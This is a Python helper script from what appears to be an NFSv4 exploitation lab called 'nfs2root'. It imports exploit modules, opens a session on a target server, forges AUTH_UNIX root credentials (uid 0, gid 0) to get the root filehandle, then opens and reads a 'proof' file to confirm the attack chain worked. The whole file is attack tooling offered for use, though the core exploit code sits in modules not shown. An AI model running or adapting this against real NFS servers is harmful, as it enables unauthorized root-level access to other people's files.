#!/usr/bin/env python3
"""Debug the proof READ: open 'r' and dump the op statuses/reply shape."""
import os
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402

CACHED = 100


def main():
    c = Z.Client(HOST, PORT, {}, "proof")
    carrier, _c, _r = c.create_session(CACHED, 4, "proof")
    print("carrier", carrier.hex()[:12], _c, _r, flush=True)
    c.seq += 1
    c.call([Z.op_sequence(carrier, c.seq, 0, 0), C2.op_reclaim_complete()],
           label="rc")
    c.seq += 1
    _st, _body, _f = c.call([Z.op_sequence(carrier, c.seq, 0, 0),
                             Z.p32(Z.OP_PUTROOTFH), Z.p32(Z.OP_GETFH)],
                            cred=Z.cred_unix(0, 0), label="rootfh")
    dirfh = next((_body[o + 4:o + 4 + Z.d32(_body, o)]
                  for n, s2, o in Z.walk(_body)[1]
                  if n == Z.OP_GETFH and not s2), None)
    print("dirfh(root)", None if not dirfh else dirfh.hex(), flush=True)
    fh = c.lookup_fh(carrier, dirfh, b"r")
    print("fh", None if not fh else fh.hex(), flush=True)
    if not fh:
        return 1
    st, sid = c.open_fh(carrier, fh, c.cid, b"readproof")
    print("open st=%s sid=%s" % (st, None if not sid else sid.hex()),
          flush=True)
    if not sid:
        return 1
    c.seq += 1
    st2, body, _f = c.call(
        [Z.op_sequence(carrier, c.seq, 0, 0),
         Z.p32(Z.OP_PUTFH) + Z.opaque(fh), Z.op_read(sid)],
        cred=Z.cred_unix(0, 0), label="read")
    print("read st=%s len=%d ops=%r" % (st2, len(body),
                                       Z.walk(body)[1][:6]), flush=True)
    print("body", body[:80].hex(), flush=True)
    data = b"".join(body[o + 8:o + 8 + Z.d32(body, o + 4)]
                    for n, s, o in Z.walk(body)[1]
                    if n == Z.OP_READ and not s)
    print("data=%r" % (data,), flush=True)
    c.t.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
